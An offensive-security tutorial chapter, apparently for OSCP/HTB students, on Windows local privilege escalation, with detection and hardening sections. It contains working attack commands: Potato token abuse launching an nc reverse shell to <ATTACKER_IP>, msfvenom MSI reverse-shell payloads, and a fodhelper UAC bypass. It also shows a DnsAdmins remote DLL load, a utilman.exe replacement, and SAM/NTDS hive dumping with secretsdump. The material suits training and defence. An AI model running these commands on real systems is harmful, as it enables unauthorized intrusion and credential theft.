---
title: "Windows Privilege Escalation"
description: "Complete Windows local privilege escalation playbook: situational awareness, token privileges (SeImpersonate, SeDebug, SeBackup, SeRestore, SeTakeOwnership, SeLoadDriver), privileged groups, service/ACL/unquoted-path/DLL hijacking, UAC bypass, detection, and exam checklist."
chapter: 5
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 5
tags: ["windows", "privesc", "seimpersonate", "services", "uac", "groups", "dll-hijacking"]
relatedLinks:
  - label: "DLL Hijacking: Three Variants with ProcMon"
    href: "/blog/dll-hijacking/"
  - label: "Windows Processes vs Programs"
    href: "/blog/processes-vs-programs/"
---

## Mental Model

Windows local privilege escalation is rarely a kernel zero-day. It almost always exploits **how the Security Reference Monitor (SRM) evaluates tokens, privileges, and discretionary ACLs**—moving from a low-privilege user token (`Medium IL`) to `NT AUTHORITY\SYSTEM` or a higher-privileged service/domain account.

---

## 1. Situational Awareness & Baseline Enumeration

Run fast native commands before dropping automated scanners:

```cmd
whoami /all                                    # User SID, groups, Integrity Level & token privileges
hostname && systeminfo                         # OS build, hotfixes (KBs), domain, architecture
net users && net localgroup administrators     # Local accounts & admin group members
schtasks /query /fo LIST /v                    # Scheduled tasks & run-as accounts
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
netstat -ano                                   # Listening localhost-only services (internal panels!)
cmdkey /list                                   # Cached Windows Credential Manager entries
```

### Automated Enumeration Suite

```cmd
# WinPEAS: comprehensive host survey (tokens, services, registry, creds, unquoted paths)
.\winPEASx64.exe

# SharpUp (C# port of PowerUp — suitable for in-memory execute-assembly)
.\SharpUp.exe audit

# Seatbelt (OPSEC-oriented host & defensive posture survey)
.\Seatbelt.exe -group=all

# PowerUp (PowerShell)
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

# Missing-patch correlation (run offline on attacker Linux host against saved systeminfo.txt)
python3 wes.py systeminfo.txt --impact "Elevation of Privilege"
```

---

## 2. Abusing Windows Token Privileges (`whoami /priv`)

Even when a privilege reads **`Disabled`**, if it is *assigned* to your token, any tool can enable it immediately via `AdjustTokenPrivileges` without elevation.

| Privilege | Underlying Mechanism | Impact | Primary Tool / Abuse |
|---|---|---|---|
| **`SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege`** | Allows impersonating a client token connecting to a local RPC/named pipe (DCOM/Print Spooler/Named Pipe) | Direct `SYSTEM` | `GodPotato`, `PrintSpoofer`, `SweetPotato`, `RoguePotato` |
| **`SeDebugPrivilege`** | Bypasses DACL checks when opening non-PPL processes (`OpenProcess`) | Direct `SYSTEM` | Steal `winlogon.exe` token or dump `lsass.exe` |
| **`SeBackupPrivilege`** | Opens files with `FILE_FLAG_BACKUP_SEMANTICS`, bypassing read DACLs | Local/Domain Admin | `reg save hklm\sam`, `diskshadow` + `robocopy /b` for `NTDS.dit` |
| **`SeRestorePrivilege`** | Bypasses write DACLs on any file/registry key | Direct `SYSTEM` | Overwrite service binary or `utilman.exe` |
| **`SeTakeOwnershipPrivilege`** | Grants `WRITE_OWNER` on any object, allowing caller to assign themselves ownership & `FullControl` | Direct `SYSTEM` | `takeown /f` + `icacls /grant` |
| **`SeLoadDriverPrivilege`** | Permits loading kernel-mode drivers (`NtLoadDriver`) | Ring 0 / `SYSTEM` | Load signed vulnerable driver (`Capcom.sys` / BYOVD) |

### Practical Privilege Abuse Commands

```cmd
# 1. SeImpersonatePrivilege — GodPotato (Windows 10/11 & Server 2016–2022)
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\Temp\nc.exe <ATTACKER_IP> 4444 -e cmd.exe"

# PrintSpoofer (Server 2016/2019 & Windows 10)
PrintSpoofer64.exe -i -c powershell.exe

# 2. SeTakeOwnershipPrivilege -> hijack binary
takeown /f "C:\Windows\System32\utilman.exe"
icacls "C:\Windows\System32\utilman.exe" /grant "%USERNAME%":F
copy C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe

# 3. SeBackupPrivilege -> dump offline SAM/SYSTEM/SECURITY hives
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive
# Offline parse on Linux:
# impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
```

---

## 3. Abusing Built-In Privileged Groups

| Group | Escalation Path |
|---|---|
| **Backup Operators** | Holds `SeBackupPrivilege` & `SeRestorePrivilege` — read `NTDS.dit` via shadow copy or dump `SAM`/`SYSTEM` |
| **Server Operators** | Can modify service `binPath` and start/stop services on Domain Controllers |
| **Print Operators** | Holds `SeLoadDriverPrivilege` — load a vulnerable driver to reach Ring 0 |
| **DnsAdmins** | Can register a custom DLL loaded by `dns.exe` (`SYSTEM` on DC) |
| **Hyper-V Administrators** | Mount host drives or create VMs/hardlinks to overwrite protected files |
| **Event Log Readers** | Query Security/PowerShell logs (`wevtutil qe Security`) for accidentally logged credentials |

```cmd
# Server Operators: hijack existing service binary path (NOTE the space after binPath=)
sc config VSS binPath= "cmd /c net localgroup administrators <USER> /add"
sc stop VSS && sc start VSS

# DnsAdmins: load arbitrary plugin DLL into dns.exe (SYSTEM on DC)
dnscmd.exe /config /serverlevelplugindll \\<ATTACKER_IP>\share\payload.dll
sc.exe stop dns && sc.exe start dns
```

---

## 4. Vulnerable Services, Unquoted Paths & Registry Misconfigurations

### A. Weak Service Permissions (`SERVICE_CHANGE_CONFIG`)

```cmd
# Enumerate modifiable services with Sysinternals accesschk.exe
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv "%USERNAME%" * /accepteula

# Check a specific service's start/stop & modify rights
sc qc <SERVICE>
sc config <SERVICE> binPath= "C:\Temp\shell.exe"
sc stop <SERVICE> && sc start <SERVICE>
```

### B. Unquoted Service Paths

When `binPath` contains spaces **without surrounding double quotes** (e.g., `C:\Program Files\App Folder\Service.exe`), Windows `CreateProcess` tries each space boundary in order:
1. `C:\Program.exe`
2. `C:\Program Files\App.exe`
3. `C:\Program Files\App Folder\Service.exe`

Check intermediate directory ACLs with `icacls "C:\Program Files\App Folder"`. If writable, drop your binary at the matching path and restart the service (or wait for reboot).

### C. Weak File / `PATH` Permissions & DLL Hijacking

If a `SYSTEM` service executes a binary or loads a missing DLL from a user-writable directory, overwrite the binary or perform **DLL search-order hijacking** (see [DLL Hijacking deep dive](/blog/dll-hijacking/)).

### D. `AlwaysInstallElevated`

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If **both** return `0x1`, any standard user can execute an arbitrary `.msi` package as `SYSTEM`:

```bash
# Attacker: build MSI reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f msi -o priv.msi
```

```cmd
# Target: silent install runs as SYSTEM
msiexec /quiet /qn /i C:\Temp\priv.msi
```

---

## 5. User Account Control (UAC) Bypass

When a user is in `Administrators` with a **filtered token** (`whoami /groups` shows `Medium Mandatory Level`), UAC gates elevation to `High IL`. Auto-elevating binaries (`fodhelper.exe`, `eventvwr.exe`, `computerdefaults.exe`) trust `HKCU\Software\Classes\ms-settings\Shell\Open\command` before `HKLM`:

```powershell
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value "C:\Temp\shell.exe"
New-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

> **OPSEC:** `fodhelper` registry hijacking is heavily signatured by Defender/EDR. Use only inside authorized labs and clean up `HKCU:\Software\Classes\ms-settings` immediately afterward.

---

## 6. Credential Pillaging & Kernel Exploits

- **History & configs:** `(Get-PSReadlineOption).HistorySavePath` (`ConsoleHost_history.txt`), `Unattend.xml`, `sysprep.inf`, IIS `web.config`, `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` (`DefaultPassword`), PuTTY/WinSCP sessions.
- **Named pipes:** `[System.IO.Directory]::GetFiles("\\.\pipe\")` for weak ACLs allowing privileged IPC injection.
- **Kernel exploits:** Treat as a **last resort**—failed exploitation risks BSODs and service disruption.

---

## 7. Mechanics, Limits & Defensive Telemetry

### Token and Privilege Mechanics
Windows access tokens contain a user SID, group SIDs, privileges, integrity level, session ID, and logon type. A process runs with a **primary token**; threads can temporarily use **impersonation tokens** via `ImpersonateLoggedOnUser`/`SetThreadToken`. Privileges are capabilities separate from DACLs: `SeDebugPrivilege` changes how the kernel performs access checks for certain process/thread objects (not a blanket bypass of every object DACL, and not effective against PPL processes). `SeBackupPrivilege`/`SeRestorePrivilege` change file/registry access behavior only when the calling code requests the corresponding access and the privilege is enabled — tools must request `FILE_FLAG_BACKUP_SEMANTICS` or equivalent APIs; simply holding the privilege does not make every copy automatically succeed. `SeTakeOwnershipPrivilege` grants write-owner access, but assigning ownership does not itself grant read/write; an additional ACL change and often a new handle are needed. `SeImpersonatePrivilege` lets a process call `ImpersonateNamedPipeClient`/`CreateProcessWithTokenW` under constraints; token stealing requires a token with sufficient integrity/privileges, and many potato-style exploits depend on specific service/COM/network conditions that patched Windows versions or hardened configurations may not satisfy.

### Service, Registry, and Installation Misconfigurations
- **Service DACLs:** `sc config` succeeds only if the caller has `SERVICE_CHANGE_CONFIG` (or equivalent) on the service. Restarting a service may require start/stop rights; some services cannot be stopped without reboot or have dependencies. Changing `binPath` does not execute code until the service starts (or the system reboots).
- **Unquoted service paths:** the exact search sequence depends on the path string and `CreateProcess` quoting rules; writable intermediate directories are the exploitable condition. Newer Windows still allow unquoted paths; the fix is quoting the path and locking down directory ACLs.
- **`AlwaysInstallElevated`:** both `HKLM` and `HKCU` policy values must be set; this is disabled by default and often blocked by application control. MSI execution is still subject to installer policy and service account context.
- **UAC bypasses:** UAC is an elevation prompt, not a security boundary (`Microsoft` has repeatedly stated this); bypass techniques target auto-elevating binaries or COM interfaces and are sensitive to Windows build and patch level. They generally require the user to already be an administrator with a filtered token. The `fodhelper`/`ms-settings` registry path is well known and heavily monitored; cleanup and lab-only use are essential. Enabling UAC at "Always Notify" raises friction but does not stop every auto-elevation path.
- **Kernel exploits:** matching `systeminfo` hotfixes to exploit databases is suggestive, not proof; versions/build numbers can be backported or missing patches listed incorrectly. Exploits can crash the kernel, trigger BitLocker recovery, or corrupt state; validate in a lab first.

### Detection & Telemetry
Useful signals include service creation/modification (`7045`, `4697`, `4657` registry changes for service keys), process creation with suspicious parent/child relationships (service host spawning `cmd`/`powershell`), unexpected token/privilege use (advanced audit `4672`/`4673`/`4674`), writes to service binaries or `utilman.exe`, and registry changes under `HKCU\Software\Classes\ms-settings` or `CurrentVersion\Policies\System` (UAC). `SeDebugPrivilege` enabled in a non-security process or handle opens against sensitive processes should be correlated with source image/signature. Baseline legitimate administrators and patch tools to reduce noise.

*Limits:* privilege names do not equal exploitability, local enumeration tools generate distinctive process/network activity, and some misconfigurations require a reboot or specific user context to exploit. Report the concrete mechanism (for example, writable service binary path with `SERVICE_CHANGE_CONFIG`) and the verified impact rather than only a tool finding.

---

## 8. Detection, Hardening & Exam Checklist

**Detection & Hardening:**
- Monitor **Event ID `7045` / `4697`** (new/modified services), **Event ID `4672`** (special privileges assigned), and `SeLoadDriverPrivilege` / `SeDebugPrivilege` anomalies.
- Keep `AlwaysInstallElevated` disabled (`0x0`), audit service DACLs and unquoted paths, minimize `DnsAdmins`/`Server Operators`/`Backup Operators` memberships, and set UAC to **Always Notify**.
- Monitor registry changes to auto-elevating binary hijack keys and process creation where `svchost.exe`/service hosts spawn shells; restrict who can write to service directories and use WDAC/application control where feasible.

**HTB / THM / OSCP Exam Checklist:**
1. `whoami /all` — inspect every privilege and group membership.
2. Check PowerShell history, `cmdkey /list`, `Unattend.xml`, and `Winlogon` AutoLogon creds.
3. Audit non-Microsoft services, unquoted paths, and writable `PATH` folders.
4. Check `AlwaysInstallElevated` in both `HKLM` and `HKCU`.
5. Run `WinPEASx64.exe` / `SharpUp.exe` and inspect `netstat -ano` for localhost-only admin panels.
6. Correlate `systeminfo` patches against `wes.py` only after configuration/credential paths are exhausted.

---

## 9. Complete Windows Privilege & Token Reference

### Access Tokens, Integrity Levels & UAC

A Windows logon creates an **access token** containing the user SID, group SIDs, privileges, integrity level, session ID, and logon type. Authorization checks compare the token against object DACLs and mandatory integrity labels; privilege checks look for enabled privileges in the token. UAC gives administrators a **filtered (Medium IL) token** and a linked **elevated (High IL) token**; `runas`/UAC consent switches tokens. A standard user cannot UAC-bypass into an administrator token—it only elevates from the user's own admin split token. Local SYSTEM is Integrity Level System, higher than High.

Key token concepts:

- **Privileges are disabled by default** even when present in a token; an application calls `AdjustTokenPrivileges` or APIs that enable them. `whoami /priv` showing `Disabled` means the account *has* the privilege; it can often be enabled by a process.
- **Integrity levels:** Untrusted < Low < Medium < High < System. A lower-IL process cannot generally write to higher-IL objects even if DACL allows it.
- **Logon types:** 2 Interactive, 3 Network, 4 Batch, 5 Service, 8 NetworkCleartext, 9 NewCredentials (`runas /netonly`), 10 RemoteInteractive (RDP), 11 CachedInteractive. Type 3/4/5 tokens and delegation matter for credential reuse and network authentication.
- **Service accounts:** `LocalSystem` (SYSTEM), `LocalService`, `NetworkService`, and virtual accounts (`NT SERVICE\*`) have different privileges and network identities. A service running as SYSTEM executing attacker-controlled code yields SYSTEM.

### Privilege Abuse Matrix

| Privilege | Typical Holder | Practical Impact / Abuse Path | Constraints & Telemetry |
|---|---|---|---|
| `SeImpersonatePrivilege` | Administrators, service accounts, IIS/SQL app pools | Impersonate a privileged token via named pipes → SYSTEM (Potato family) | Needs a service/named pipe token to trigger; modern EDR watches `CreateProcessWithTokenW`, potato tool patterns |
| `SeAssignPrimaryTokenPrivilege` | Service accounts, admins | Assign primary token to a process (`CreateProcessAsUser`); often paired with impersonation | Rare standalone; API telemetry |
| `SeDebugPrivilege` | Administrators | Open/extract another process memory (LSASS), duplicate tokens, bypass DACL | PPL/Credential Guard may block LSASS; highly alerted |
| `SeTakeOwnershipPrivilege` | Administrators | Take ownership of files/registry keys, then change ACLs | Doesn't grant read/write directly; needs `takeown`/`icacls` |
| `SeBackupPrivilege` | Backup Operators, admins | Read files bypassing ACLs (`robocopy /b`), dump registry hives/SAM/NTDS | Backup semantics; audit process access and file copies |
| `SeRestorePrivilege` | Backup/Administrators | Write files bypassing ACLs; replace protected binaries/config | Rare; check service restart impact |
| `SeLoadDriverPrivilege` | Administrators | Load kernel drivers; BYOVD via signed vulnerable driver | Driver signature/HVCI/blocklist; Sysmon Event ID 6, 7045, kernel telemetry |
| `SeManageVolumePrivilege` | Administrators / Server operators | Low-level volume/filesystem operations; some configurations allow arbitrary file writes via utility abuse | Version/patch dependent; test only in labs with known PoCs |
| `SeSecurityPrivilege` | Administrators | Read/clear security event log, modify SACLs | Log clearing is noisy/forensically destructive; not a generic privesc |
| `SeRelabelPrivilege` | Admins/TrustedInstaller context | Change mandatory labels/integrity; bypass some IL protections | Rare token; behavior monitored |
| `SeTcbPrivilege` | SYSTEM/TrustedInstaller | Act as part of OS; manipulate tokens/security descriptors | Very rare; no universal one-shot command |
| `SeCreateTokenPrivilege` | SYSTEM | Create arbitrary access tokens (e.g., LocalSystem) via native API | Rare; advanced token forgery |
| `SeSystemEnvironmentPrivilege` | Administrators | Modify firmware/Windows environment (`bcdedit`, EFI variables) | Boot config changes; persistence/impact rather than simple escalation |
| `SeEnableDelegationPrivilege` | Domain Admins | Configure unconstrained/constrained delegation on accounts/computers | Domain-level; enables Kerberos attacks |
| `SeMachineAccountPrivilege` | Authenticated Users by default in many domains | Join/create machine accounts (subject to `ms-DS-MachineAccountQuota`) | Precursor to RBCD/ADCS chains; audit computer account creation |
| `SeTrustedCredManAccessPrivilege` | SYSTEM/special | Access Credential Manager as trusted caller | Rare; credential theft |
| `SeIncreaseQuotaPrivilege` | Administrators/service accounts | Increase working set/quota; used in some token/process manipulation techniques | Usually secondary to another primitive |
| `SeShutdownPrivilege` / `SeRemoteShutdownPrivilege` | Admins/Users | Shutdown local/remote system | Availability impact only |
| `SeUndockPrivilege` | Users | Undock workstation | Not an escalation |
| `SeChangeNotifyPrivilege` | Almost all | Bypass traverse checking on directories | Normal; low security significance; useful for path traversal awareness |
| `SeNetworkLogonRight` (right, not priv) | Users | Network logon (SMB, etc.) | Not listed in `whoami /priv`; configured via security policy |

---

## 10. Advanced Enumeration Commands & Tool Usage

### Native PowerShell / CMD Survey

```powershell
# Identity, privileges, groups, integrity, logon sessions
whoami /all
whoami /priv
whoami /groups
whoami /user
klist
cmdkey /list
query user

# OS, hotfixes, architecture, installed software
systeminfo
Get-ComputerInfo
Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 20
Get-CimInstance Win32_OperatingSystem | Select-Object Caption,Version,BuildNumber,OSArchitecture,LastBootUpTime
Get-ChildItem 'C:\Program Files','C:\Program Files (x86)' -Directory -ErrorAction SilentlyContinue | Select-Object FullName
Get-ItemProperty 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*',
  'HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*' -ErrorAction SilentlyContinue |
  Select-Object DisplayName,DisplayVersion,InstallDate,Publisher | Sort-Object DisplayName

# Services, paths, accounts and writable directories
Get-CimInstance Win32_Service | Select-Object Name,DisplayName,State,StartMode,StartName,PathName | Sort-Object Name
Get-CimInstance Win32_Service | Where-Object {
  $_.PathName -match ' ' -and $_.PathName -notmatch '^"' -and $_.PathName -notmatch '^\w:\\Windows\\'
} | Format-Table Name,PathName
Get-ScheduledTask | ForEach-Object {
  [pscustomobject]@{TaskPath=$_.TaskPath; TaskName=$_.TaskName; State=$_.State; RunAs=$_.Principal.UserId;
    Actions=($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join ' | '}
} | Format-Table -AutoSize
Get-ChildItem 'C:\ProgramData','C:\Users\Public','C:\Windows\Temp' -Recurse -Force -ErrorAction SilentlyContinue |
  Where-Object { $_.Attributes -match 'Directory' } | Select-Object FullName,Attributes
```

### Permission and ACL Checks

```cmd
:: Sysinternals AccessChk (use -accepteula once; suitable for automated triage)
accesschk.exe -uwcqv "Users" *
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwdqs "Users" "C:\Program Files\*"
accesschk.exe -k "HKLM\SYSTEM\CurrentControlSet\Services\*"
accesschk.exe -dqv "C:\Windows\Temp"
icacls "C:\Program Files\SomeApp" /T /C
icacls "C:\Program Files\SomeApp\service.exe"
takeown /?   :: syntax reference only
```

```powershell
# PowerShell ACL review for files, services registry keys, and scheduled tasks
Get-Acl 'C:\Program Files\SomeApp' | Format-List Owner,AccessToString
Get-Acl 'HKLM:\SYSTEM\CurrentControlSet\Services\SomeService' | Format-List
$acl = Get-Acl 'C:\Program Files\SomeApp\service.exe'
$acl.Access | Select-Object IdentityReference,FileSystemRights,AccessControlType,IsInherited | Format-Table
# Find world/authenticated-user writable directories under Program Files and ProgramData
Get-ChildItem 'C:\Program Files','C:\ProgramData' -Directory -Recurse -ErrorAction SilentlyContinue | ForEach-Object {
  $p=$_.FullName; $a=Get-Acl $p -ErrorAction SilentlyContinue
  if ($a.Access | Where-Object { $_.IdentityReference -match 'Users|Authenticated Users|Everyone' -and $_.FileSystemRights -match 'Write|Modify|FullControl' -and $_.AccessControlType -eq 'Allow' }) { $p }
}
```

### Offensive Enumeration Tool Quick Reference

| Tool | Common Usage | Best For |
|---|---|---|
| `winPEASx64.exe` / `winPEASany.exe` | `winPEASx64.exe` (interactive) or `winPEASx64.exe log=C:\Temp\winpeas.txt` (OPSEC: use quiet output in labs) | Broad automated host triage; color output confirms candidates that you must manually verify |
| `PowerUp.ps1` | `Import-Module .\PowerUp.ps1; Invoke-AllChecks` | Service, registry, GPP, unattended, DLL, AutoRun checks in PowerShell |
| `SharpUp.exe` | `SharpUp.exe audit` | C# in-memory equivalent of PowerUp checks |
| `Seatbelt.exe` | `Seatbelt.exe -group=all` | Comprehensive local/remote/defensive posture introspection |
| `PrivescCheck.ps1` | `.\PrivescCheck.ps1 -Extended` | Deep user/system posture report (HTML/TXT output supported) |
| `BeRoot.exe` | `BeRoot.exe` | Quick local misconfiguration audit |
| `WinPwn.ps1`? | only if validated in your lab | Automation wrapper; never run unverified binaries in production |
| `wes.py` / `windows-exploit-suggester` | `python3 wes.py systeminfo.txt -o findings.csv` | Correlate missing KBs with exploitability; patch correlation only, not proof |
| `SearchSploit` | `searchsploit Microsoft Windows 10 19045` | Offline exploit database lookup |
| `Metasploit` | `use post/multi/recon/local_exploit_suggester; run` | Candidate exploit modules for a session; validate on matching build |

**Tool trust warning:** Download offensive binaries only from official repositories, verify hashes, and run them in an isolated lab first. EDR may quarantine or alert on known tool signatures; compile/rename only in authorizations where allowed, and prefer native commands for low-noise enumeration.

---

## 11. SeImpersonate & Potato-Family Deep Dive

`SeImpersonatePrivilege` allows a process to call `ImpersonateLoggedOnUser`/`SetThreadToken` with an existing token handle. Windows services and RPC/named-pipe servers often run as SYSTEM and connect to attacker-controlled named pipes using their service token. If you can coerce such a privileged process to connect to your pipe and then dupe/impersonate that token, you can spawn a process as SYSTEM.

The “Potato” tools exploit this pattern through different transports/triggers:

```cmd
:: Check whether you hold the privilege (even if shown as Disabled)
whoami /priv | findstr /I "Impersonate AssignPrimaryToken"

:: GodPotato — common modern Windows 10/11 & Server labs (verify target build)
GodPotato.exe -cmd "cmd /c whoami > C:\Temp\godpot.txt"

:: PrintSpoofer — spooler named pipe; requires Spooler service reachable
PrintSpoofer64.exe -i -c "cmd /c whoami"
PrintSpoofer64.exe -c "cmd /c whoami"

:: JuicyPotato — legacy, requires suitable COM CLSID and may fail on newer builds
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c whoami" -t * -c "{CLSID}"

:: JuicyPotatoNG — updated JuicyPotato
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"

:: RoguePotato — requires attacker-controlled redirector on port 135 (lab only)
RoguePotato.exe -r <ATTACKER_IP> -e "cmd.exe /c whoami" -l 9999
```

**Caveats that matter in real engagements:**

- `SeImpersonate` is only useful if a _privileged_ process is coerced into connecting to the attacker's pipe/server. If no suitable trigger exists or the endpoint is patched/disabled (for example, Print Spooler removed), the tool fails.
- `JuicyPotato` relies on DCOM/COM activation CLSIDs that vary by OS build and may be patched; never report “Potato works” without a successful, reproducible lab/engagement result.
- `PrintSpoofer`/`Spooler` attacks depend on the Spooler service and access. PrintNightmare (CVE-2021-34527) is a separate patched vulnerability, not a requirement for basic PrintSpoofer token impersonation.
- Defenders: remove unnecessary Spooler on servers/workstations, use gMSA/service accounts with minimal privileges, block service-to-workstation pipes where possible, monitor named-pipe creation, token manipulation, `CreateProcessWithTokenW`/`CreateProcessAsUser`, and known Potato binaries.

---

## 12. Service, Task, Registry, DLL & Backup Abuse Cookbook

### Unquoted Service Path & Weak Service Permissions

```cmd
:: Find auto-start services with unquoted paths containing spaces
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows\\" | findstr /i /v "\""

:: Inspect a service and its permissions
sc qc "SomeService"
sc sdshow "SomeService"
accesschk.exe -uwcqv "Users" "SomeService"
accesschk.exe -uwcqv "Authenticated Users" "SomeService"

:: Weak SERVICE_CHANGE_CONFIG -> replace binPath and restart
sc config "SomeService" binPath= "cmd /c whoami > C:\ProgramData\svc.txt"
sc stop "SomeService"
sc start "SomeService"
sc config "SomeService" binPath= "C:\Program Files\SomeApp\original.exe"
```

For an **unquoted path** such as `C:\Program Files\Vulnerable App\service.exe`, Windows tries `C:\Program.exe`, then `C:\Program Files\Vulnerable.exe`, then `C:\Program Files\Vulnerable App\service.exe`. If you can write to one of the earlier directories and restart the service (or wait for reboot), your binary runs with the service's account. Restarting services may disrupt business; first check dependence (`sc enumdepend`), start type, and RoE constraints.

### Scheduled Tasks & Registry Persistence/Privilege Abuse

```cmd
:: Review scheduled tasks, binary/script paths, and permissions
schtasks /query /fo LIST /v
schtasks /query /tn "\Microsoft\SomeTask" /xml
Get-ScheduledTask | Get-ScheduledTaskInfo
icacls "C:\Program Files\SomeApp\script.ps1"
:: If a SYSTEM task executes a user-writable script/binary, replace it and wait for the trigger (or run the task if permitted).
:: Example harmless lab trigger:
schtasks /run /tn "\SomeTask"
```

Registry checks to perform:

```cmd
:: Run keys and startup locations
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v Startup

:: AlwaysInstallElevated must be enabled under BOTH HKCU and HKLM
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: Autologon / Winlogon secrets and shell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AutoAdminLogon

:: Image File Execution Options debugger abuse (requires ability to write key)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s
```

If `AlwaysInstallElevated` is `0x1` in both hives, an MSI built for a benign callback installs as SYSTEM:

```bash
# Attacker (authorized lab)
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<IP> LPORT=443 -f msi -o evil.msi
# Target
msiexec /quiet /qn /i C:\Temp\evil.msi
```

### DLL Search-Order Hijacking & Writable Program Files

Use **Process Monitor** on a lab host to identify missing DLLs loaded by a privileged process: filter `Operation is CreateFile`, `Result is NAME NOT FOUND`, `Path ends with .dll`. If the process searches a user-writable directory before `System32`/program directory, place a malicious DLL there with the expected exports and trigger the process. Common hijack points: service binaries, scheduled tasks, `rundll32`/`regsvr32`/`mshta`, application updateers, and `PATH` entries. Modern Windows SafeDLLSearchMode reduces some paths, but current-directory/application-directory hijacking remains relevant when those directories are writable. Validate with `Procmon` and test on the target OS version; EDR detects DLL load from unusual paths.

```cmd
:: Find writable directories in PATH
for %p in ("%PATH:;=" "%") do @echo %~p
accesschk.exe -dqv "C:\ProgramData"
```

### Backup Operators, SeBackup/SeRestore & Registry Hive Extraction

With `SeBackupPrivilege` (often held by Backup Operators—members may not be local admin):

```cmd
:: Copy protected files using backup semantics
robocopy /b C:\Windows\System32\config C:\Temp\hives SAM SYSTEM SECURITY
robocopy /b C:\Windows\NTDS C:\Temp\NTDS ntds.dit
:: Save registry hives directly
reg save HKLM\SAM C:\Temp\sam.hive /y
reg save HKLM\SYSTEM C:\Temp\system.hive /y
reg save HKLM\SECURITY C:\Temp\security.hive /y
```

Offline parse on Linux:

```bash
impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
impacket-secretsdump -ntds ntds.dit -system system.hive LOCAL
```

`SeTakeOwnership` can take a protected binary/key, then grant write access; `SeRestore` can write over protected files with backup semantics. Both are powerful but require care to avoid breaking services. `DnsAdmins` can load a malicious DLL into `dns.exe` on a DC (when DNS service is present) via `dnscmd /config /serverlevelplugindll`; Server Operators can modify services; both are high-value group memberships to check.

---

## 13. UAC, AppLocker/WDAC and Kernel Exploit Boundaries

### UAC Bypass

UAC bypass escalates from a **Medium-IL administrator process** to High-IL using a trusted auto-elevating Windows binary. It does **not** turn a standard user into administrator. Examples include registry hijacking of `fodhelper.exe`/`computerdefaults.exe` (`ms-settings` protocol), `eventvwr.exe` (`mscfile`), `sdclt.exe`, `cmstp.exe`, and many others cataloged in `UACME` for research. Newer Windows builds/EDR block common paths and alert on registry writes under `HKCU\Software\Classes`.

```cmd
:: Lab example: conceptually inspect whether a known auto-elevating binary exists
where fodhelper.exe
where computerdefaults.exe
reg query "HKCU\Software\Classes\ms-settings\Shell\Open\command"
:: Do not casually run UAC bypass scripts on production hosts; use an isolated lab and follow authorization.
```

Fixes: require UAC for admins (`Prompt for consent` or credentials), remove admin rights from daily users, block child processes of auto-elevating binaries, monitor registry modifications to protocol handlers, and use **Administrator Protection**/elevation controls where available.

### AppLocker & WDAC Bypass Concepts

Application control policies restrict which binaries/scripts can execute based on hashes, paths, publishers, or attributes. Bypass research focuses on **trusted binaries executing attacker code** or **writeable allow-listed paths**, not breaking the policy engine itself. Common checks:

```powershell
Get-AppLockerPolicy -Effective -Xml
Get-AppLockerPolicy -Local | Format-List
Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard |
  Select-Object VirtualizationBasedSecurityStatus,CodeIntegrityPolicyEnforcementStatus,UsermodeCodeIntegrityPolicyEnforcementStatus
citool --info
```

If AppLocker rules allow `C:\Windows\*` or default Program Files paths, attackers may use built-in script hosts, `.NET` compilers, installers, or copy files into writable allowed directories. However, **WDAC + HVCI + script enforcement + blocked LOLBins** close many of these paths. Test version-specific techniques only in an authorized lab; never assume a bypass works without a successful target run.

### Kernel / Patch-Correlation Workflow

Missing-patch correlation is high-risk because an exploit for the wrong build can crash the host. Workflow:

